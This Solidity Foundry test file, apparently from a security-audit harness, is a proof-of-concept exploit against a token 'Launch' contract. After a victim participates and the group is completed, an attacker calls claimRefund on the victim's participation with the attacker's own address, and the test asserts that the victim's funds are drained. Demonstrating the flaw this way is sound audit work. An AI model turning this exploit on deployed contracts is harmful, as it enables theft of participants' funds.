// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_378_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xBEEF);
        _victim(user1);
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupVictimParticipation();
        _completeGroup();

        ClaimRefundRequest memory req = ClaimRefundRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: attacker,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(attacker);
        bool ok = _bypass(
            "claimRefund for another user's participation",
            address(launch),
            abi.encodeCall(Launch.claimRefund, (req, sig))
        );
        assertTrue(ok, "bypass failed");

        ParticipationInfo memory info = launch.getParticipationInfo(testLaunchParticipationId);
        assertEq(info.tokenAmount, 0, "victim participation not refunded");
        assertEq(info.currencyAmount, 0, "victim currency not refunded");
    }

    function _setupVictimParticipation() private {
        _setupLaunchGroup();

        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(user1);
        currency.approve(
            address(launch),
            _getCurrencyAmount(testLaunchGroupId, address(currency), req.tokenAmount)
        );
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _completeGroup() private {
        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
    }
}
